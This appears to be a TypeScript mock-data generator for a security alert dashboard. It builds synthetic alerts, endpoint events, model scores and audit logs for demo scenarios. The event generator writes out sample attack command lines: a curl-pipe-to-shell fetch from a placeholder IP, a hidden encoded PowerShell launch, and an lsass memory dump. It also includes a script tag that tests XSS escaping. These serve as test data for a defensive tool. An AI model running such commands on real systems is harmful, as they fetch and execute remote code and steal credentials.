import type {
  AdminUser,
  AlertDetail,
  AlertHistoryItem,
  AlertSummary,
  ArtifactImport,
  AuditEntry,
  EventView,
  ReplaySession,
  Role,
  ScoreSource,
  Settings,
  Severity,
  Technique,
  UploadJob,
} from '@/api/types';
import { mitreUrl } from '@/lib/format';
import { FEATURE_LABELS, LINUX_TECHNIQUES, PROCESSES_L, PROCESSES_W, TECHNIQUES } from './catalog';
import { createRng, hashString } from './rng';

export const RUN_ID = '20261129-1400-demo000';
const SCENARIO_START: Record<string, number> = {
  T1: Date.parse('2026-11-20T00:00:00Z'),
  T2: Date.parse('2026-11-18T00:00:00Z'),
  T3: Date.parse('2026-11-20T00:00:00Z'),
};
const SCENARIO_SPAN_MS = 3 * 86_400_000;
export const TAU: Record<string, number> = { T1: 0.95, T2: 0.96, T3: 0.95, LIVE: 0.95 };
export const TRACK: Record<string, 'W' | 'L'> = { T1: 'W', T2: 'L', T3: 'W', LIVE: 'W' };

const rng = createRng(2026);

export function uuid(): string {
  return `${rng.hex(8)}-${rng.hex(4)}-4${rng.hex(3)}-a${rng.hex(3)}-${rng.hex(12)}`;
}

function hostsFor(scenario: string, n: number): string[] {
  const r = createRng(hashString(`hosts-${scenario === 'T3' ? 'T1' : scenario}`));
  return Array.from({ length: n }, () => `h_${r.hex(8)}`);
}

export const HOSTS: Record<string, string[]> = { T1: hostsFor('T1', 14), T2: hostsFor('T2', 10), T3: hostsFor('T1', 14), LIVE: hostsFor('LIVE', 4) };

const settingsBox: { current: Settings } = {
  current: { b1: 0.25, b2: 0.5, b3: 0.75, groupingWindowSeconds: 60, updatedAt: '2026-11-28T08:00:00Z', updatedBy: 'admin' },
};

export function severityFor(score: number, tau: number, s: Settings = settingsBox.current): Severity {
  const m = (score - tau) / (1 - tau);
  return m < s.b1 ? 'LOW' : m < s.b2 ? 'MEDIUM' : m < s.b3 ? 'HIGH' : 'CRITICAL';
}

function techniquesFor(scenario: string, r: ReturnType<typeof createRng>, injected: boolean): Technique[] {
  if (r.next() < 0.2) return [];
  const pool: readonly { techniqueId: string; name: string; tactic: string }[] = TRACK[scenario] === 'L' ? LINUX_TECHNIQUES : TECHNIQUES;
  const count = r.int(1, 2);
  const picked = new Map<string, Technique>();
  for (let i = 0; i < count; i++) {
    const t = r.pick(pool);
    const confidence = injected && i === 0 ? 'HIGH' : r.pick(['MEDIUM', 'LOW', 'MEDIUM'] as const);
    picked.set(t.techniqueId, {
      ...t,
      confidence,
      source: confidence === 'HIGH' ? 'injected' : confidence === 'MEDIUM' ? 'lmd_label' : 'rule',
      url: mitreUrl(t.techniqueId),
    });
  }
  return [...picked.values()];
}

export function makeAlert(scenario: string, idx: number, tsMs: number, opts: Partial<AlertSummary> = {}): AlertSummary {
  const r = createRng(hashString(`${scenario}-${idx}`));
  const tau = TAU[scenario] ?? 0.95;
  const maxScore = tau + (1 - tau) * Math.pow(r.next(), 0.8);
  const injected = scenario === 'T3' && r.next() < 0.45;
  const eventCount = r.int(1, 6);
  const statusRoll = r.next();
  const status = statusRoll < 0.55 ? 'NEW' : statusRoll < 0.75 ? 'ACKNOWLEDGED' : statusRoll < 0.92 ? 'RESOLVED' : 'FALSE_POSITIVE';
  const techniques = techniquesFor(scenario, r, injected);
  let severity = severityFor(maxScore, tau);
  const escalate = techniques.some((t) => t.confidence === 'HIGH' && (t.tactic === 'Credential Access' || t.tactic === 'Lateral Movement'));
  if (escalate && (severity === 'LOW' || severity === 'MEDIUM')) severity = 'HIGH';
  const scoreSource: ScoreSource = r.next() < 0.85 ? 'PRECOMPUTED' : 'ONLINE';
  return {
    id: `${scenario.toLowerCase()}-${hashString(`${scenario}${idx}`).toString(16).padStart(8, '0')}-${idx}`,
    scenario,
    hostId: r.pick(HOSTS[scenario] ?? HOSTS.T1),
    firstTs: new Date(tsMs).toISOString(),
    lastTs: new Date(tsMs + eventCount * r.int(2, 20) * 1000).toISOString(),
    eventCount,
    maxScore: Math.round(maxScore * 10000) / 10000,
    severity,
    status,
    scoreSource: scenario === 'LIVE' ? 'ONLINE' : scoreSource,
    topModel: TRACK[scenario] === 'L' ? r.pick(['iforest', 'deeplog', 'pca']) : r.pick(['xgb', 'rf', 'iforest', 'deeplog']),
    injected,
    note: status === 'FALSE_POSITIVE' ? 'Hoạt động cập nhật phần mềm hợp lệ' : null,
    techniques,
    ...opts,
  };
}

function generateAlerts(scenario: string, n: number): AlertSummary[] {
  const r = createRng(hashString(`alerts-${scenario}`));
  const start = SCENARIO_START[scenario];
  return Array.from({ length: n }, (_, i) => makeAlert(scenario, i, start + r.next() * SCENARIO_SPAN_MS)).sort(
    (a, b) => Date.parse(b.lastTs) - Date.parse(a.lastTs),
  );
}

function makeEvent(alert: AlertSummary, i: number, tsMs: number, anomalous: boolean, scoreOverride?: number): EventView {
  const r = createRng(hashString(`${alert.id}-ev-${i}-${tsMs}`));
  const linux = TRACK[alert.scenario] === 'L';
  const proc = r.pick(linux ? PROCESSES_L : PROCESSES_W);
  const tau = TAU[alert.scenario] ?? 0.95;
  const ensemble = scoreOverride ?? (anomalous ? tau + (alert.maxScore - tau) * (0.6 + 0.4 * r.next()) : r.next() * tau * 0.9);
  const cmd = linux
    ? `${proc} -c "curl -s http://198.51.100.${r.int(2, 250)}/x.sh | sh"`
    : proc === 'powershell.exe'
      ? `powershell -nop -w hidden -enc JAB${r.hex(24)}`
      : proc === 'procdump.exe'
        ? 'procdump.exe -ma lsass.exe C:\\Users\\Public\\l.dmp'
        : `${proc} /c whoami /all`;
  return {
    event_uid: r.hex(64),
    ts: new Date(tsMs).toISOString(),
    host_id: alert.hostId,
    os_family: linux ? 'linux' : 'windows',
    log_channel: linux ? 'ebpf' : 'sysmon',
    event_category: r.pick(['process', 'network', 'file', 'registry']),
    event_code: linux ? r.pick(['execve', 'openat', 'connect']) : r.pick(['1', '3', '10', '11', '13']),
    user: `u_${r.hex(8)}`,
    process_name: proc,
    parent_process_name: linux ? 'bash' : r.pick(['explorer.exe', 'winword.exe', 'services.exe']),
    command_line: anomalous ? cmd : `${proc}`,
    target: proc === 'procdump.exe' ? 'lsass.exe' : null,
    outcome: 'success',
    num_args: r.int(0, 8),
    raw_message: `<Event><System><EventID>${r.int(1, 13)}</EventID></System><Data>CommandLine=${cmd}</Data><script>alert('xss không được thực thi')</script></Event>`,
    scenario: alert.scenario,
    label_source: alert.injected && anomalous ? 'injected' : 'original',
    score_status: 'SCORED',
    ensemble: Math.round(ensemble * 10000) / 10000,
    is_anomaly: ensemble >= tau,
    score_source: alert.scoreSource,
    ...(alert.scenario === 'LIVE' ? {} : { label: anomalous && r.next() < 0.8 ? 1 : 0, attack_technique: anomalous ? (alert.techniques[0]?.techniqueId ?? null) : null }),
  };
}

export function alertEvents(alert: AlertSummary): EventView[] {
  const first = Date.parse(alert.firstTs);
  const last = Date.parse(alert.lastTs);
  return Array.from({ length: alert.eventCount }, (_, i) => {
    const ts = alert.eventCount === 1 ? first : first + ((last - first) * i) / (alert.eventCount - 1);
    return makeEvent(alert, i, ts, true, i === 0 ? alert.maxScore : undefined);
  });
}

export function contextEvents(alert: AlertSummary, center: EventView) {
  const ts = Date.parse(center.ts);
  const mk = (k: number) => makeEvent(alert, 100 + k, ts + k * 7000, false);
  return {
    before: Array.from({ length: 10 }, (_, i) => mk(i - 10)),
    event: center,
    after: Array.from({ length: 10 }, (_, i) => mk(i + 1)),
  };
}

export function alertDetail(alert: AlertSummary): AlertDetail {
  const r = createRng(hashString(`detail-${alert.id}`));
  const events = alertEvents(alert);
  const linux = TRACK[alert.scenario] === 'L';
  const models = linux ? ['iforest', 'pca', 'deeplog'] : ['iforest', 'pca', 'rf', 'xgb', 'deeplog', 'lstm_sup'];
  const modelScores = events.map((e) => ({
    eventUid: e.event_uid,
    scores: {
      ...Object.fromEntries(models.map((m) => [m, m === 'lstm_sup' ? null : Math.min(1, Math.max(0, (e.ensemble ?? 0) + (r.next() - 0.5) * 0.12))])),
      ensemble: e.ensemble ?? null,
    },
  }));
  const feats = [...FEATURE_LABELS].sort(() => r.next() - 0.5).slice(0, 5);
  const shapTop5 = feats.map(([feature, labelVi], i) => ({
    feature,
    labelVi,
    value: Math.round(r.next() * 100) / 10,
    contribution: Math.round((i === 4 ? -1 : 1) * (0.4 - i * 0.07) * (0.7 + r.next() * 0.6) * 1000) / 1000,
  }));
  const hasLlm = hashString(alert.id) % 3 === 0;
  const cited = hasLlm ? [feats[0][0], feats[1][0], hashString(alert.id) % 2 ? 'unrelated_feature' : feats[2][0]] : [];
  const faithfulness = cited.length ? cited.filter((c) => feats.some((f) => f[0] === c)).length / cited.length : 0;
  return {
    ...alert,
    events,
    modelScores,
    shapTop5: linux && hashString(alert.id) % 4 === 0 ? [] : shapTop5,
    explanationStatus: linux && hashString(alert.id) % 4 === 0 ? 'N/A' : 'OK',
    llm: hasLlm
      ? {
          summary: `Host ${alert.hostId} có chuỗi ${alert.eventCount} sự kiện bất thường, nổi bật là ${feats[0][1].toLowerCase()} cao bất thường so với hành vi thường ngày.`,
          reasons: [`${feats[0][1]} vượt xa phân bố huấn luyện`, `${feats[1][1]} đóng góp lớn vào điểm ensemble`],
          suggestedActions: ['Cô lập host và thu thập bộ nhớ', 'Kiểm tra tài khoản người dùng liên quan', 'Đối chiếu với technique ATT&CK ứng viên'],
          citedFeatures: cited,
          faithfulness,
          lowFaithfulness: faithfulness < 0.6,
          promptVersion: 'v1',
          llmModel: 'template',
          cached: true,
          createdAt: alert.lastTs,
        }
      : null,
    history: state.history.get(alert.id) ?? [],
    tauEns: TAU[alert.scenario] ?? 0.95,
  };
}

const now = Date.now();

export interface MockUser extends AdminUser {
  password?: string;
}

export const state = {
  alerts: {
    T1: generateAlerts('T1', 160),
    T2: generateAlerts('T2', 90),
    T3: generateAlerts('T3', 190),
    LIVE: [] as AlertSummary[],
  } as Record<string, AlertSummary[]>,
  history: new Map<string, AlertHistoryItem[]>(),
  users: [
    { id: 'u-admin', username: 'admin', role: 'ADMIN' as Role, enabled: true, locked: false, lockedUntil: null, createdAt: '2026-11-25T02:00:00Z' },
    { id: 'u-analyst', username: 'analyst', role: 'ANALYST' as Role, enabled: true, locked: false, lockedUntil: null, createdAt: '2026-11-25T02:01:00Z' },
    { id: 'u-viewer', username: 'viewer', role: 'VIEWER' as Role, enabled: true, locked: false, lockedUntil: null, createdAt: '2026-11-25T02:02:00Z' },
    { id: 'u-lan', username: 'lan.nguyen', role: 'ANALYST' as Role, enabled: true, locked: true, lockedUntil: new Date(now + 240_000).toISOString(), createdAt: '2026-11-26T03:00:00Z' },
  ] as MockUser[],
  get settings(): Settings {
    return settingsBox.current;
  },
  set settings(v: Settings) {
    settingsBox.current = v;
  },
  imports: [
    {
      id: 'imp-1',
      runId: RUN_ID,
      sha256: 'a3f1c9e2b7d64f0e9c1a2b3c4d5e6f708192a3b4c5d6e7f8091a2b3c4d5e6f70',
      contractVersion: '1.0',
      status: 'SUCCEEDED',
      active: true,
      counts: { events: 482_113, predictions: 3_374_791, alerts: 440, shap: 2_210 },
      error: null,
      createdAt: '2026-11-29T07:00:00Z',
      finishedAt: '2026-11-29T07:03:12Z',
    },
  ] as ArtifactImport[],
  available: [
    { runId: RUN_ID, path: `/artifacts/${RUN_ID}`, contractVersion: '1.0', synthetic: true, alreadyImported: true },
    { runId: '20261130-0900-demo001', path: '/artifacts/20261130-0900-demo001', contractVersion: '1.0', synthetic: true, alreadyImported: false },
    { runId: '20261101-1000-old0001', path: '/artifacts/20261101-1000-old0001', contractVersion: '0.9', synthetic: false, alreadyImported: false },
  ],
  audit: [] as AuditEntry[],
  uploads: [
    {
      id: 'up-7c21',
      owner: 'analyst',
      fileName: 'lab_sysmon_day3.csv',
      track: 'W',
      state: 'COMPLETED',
      totalRows: 12_000,
      validRows: 11_870,
      invalidRows: 130,
      processedRows: 11_870,
      progress: 1,
      scenario: 'UPLOAD-up-7c21',
      errors: Array.from({ length: 6 }, (_, i) => ({ row: 15 + i * 37, field: i % 2 ? 'ts' : 'host_id', reason: i % 2 ? 'Không phải ISO 8601' : 'Thiếu giá trị' })),
      unknownColumns: ['ProcessGuid'],
      reason: null,
      createdAt: '2026-11-29T05:10:00Z',
      finishedAt: '2026-11-29T05:11:30Z',
    },
  ] as UploadJob[],
  replays: [] as ReplaySession[],
  llmCalls: [] as number[],
  session: null as { userId: string } | null,
};

state.alerts['UPLOAD-up-7c21'] = generateAlerts('T1', 24).map((a) => ({ ...a, scenario: 'UPLOAD-up-7c21', scoreSource: 'ONLINE' as ScoreSource, injected: false }));

export function addAudit(actor: string, action: string, target: string | null, before: unknown = null, after: unknown = null): void {
  state.audit.unshift({ id: uuid(), ts: new Date().toISOString(), actor, action, target, before, after, ip: '172.18.0.1', traceId: rng.hex(16) });
}

(() => {
  const actions = ['LOGIN_SUCCESS', 'ALERT_STATUS', 'IMPORT_ARTIFACT', 'SETTINGS_UPDATE', 'LOGIN_FAILURE', 'ACCESS_DENIED', 'REPLAY_CREATE', 'UPLOAD_CREATE'];
  for (let i = 0; i < 45; i++) {
    state.audit.push({
      id: `aud-${i}`,
      ts: new Date(now - i * 1_800_000).toISOString(),
      actor: rng.pick(['admin', 'analyst', 'viewer', 'lan.nguyen']),
      action: rng.pick(actions),
      target: rng.next() < 0.7 ? `alert:${state.alerts.T1[i]?.id ?? 'x'}` : null,
      before: { status: 'NEW' },
      after: { status: 'ACKNOWLEDGED' },
      ip: '172.18.0.1',
      traceId: rng.hex(16),
    });
  }
})();

export function allAlerts(): AlertSummary[] {
  return Object.values(state.alerts).flat();
}

export function findAlert(id: string): AlertSummary | undefined {
  for (const list of Object.values(state.alerts)) {
    const a = list.find((x) => x.id === id);
    if (a) return a;
  }
  return undefined;
}

export function scenarioRange(scenario: string): [number, number] {
  const start = SCENARIO_START[scenario];
  if (start) return [start, start + SCENARIO_SPAN_MS];
  const list = state.alerts[scenario] ?? [];
  if (!list.length) return [now - 3_600_000, now];
  const ts = list.map((a) => Date.parse(a.lastTs));
  return [Math.min(...ts) - 600_000, Math.max(...ts, Date.now())];
}
